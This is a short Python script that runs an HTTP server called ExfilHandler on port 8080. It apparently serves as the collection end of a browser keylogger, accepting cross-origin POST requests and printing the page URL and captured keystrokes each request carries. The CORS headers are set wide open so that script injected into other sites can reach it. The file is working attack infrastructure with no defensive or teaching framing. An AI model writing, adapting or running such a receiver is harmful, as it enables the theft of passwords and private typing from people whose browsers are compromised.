from http.server import BaseHTTPRequestHandler, HTTPServer
import json

class ExfilHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        try:
            data = json.loads(post_data.decode('utf-8'))
            print(f"\n[+] Data Received from {data.get('url')}:")
            print(f"    Keystrokes: {data.get('keys')}")
        except Exception as e:
            print(f"[-] Error parsing data: {e}")

        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*') # Allow CORS
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()

if __name__ == '__main__':
    server_address = ('', 8080)
    print("[*] Listening on port 8080...")
    httpd = HTTPServer(server_address, ExfilHandler)
    httpd.serve_forever()
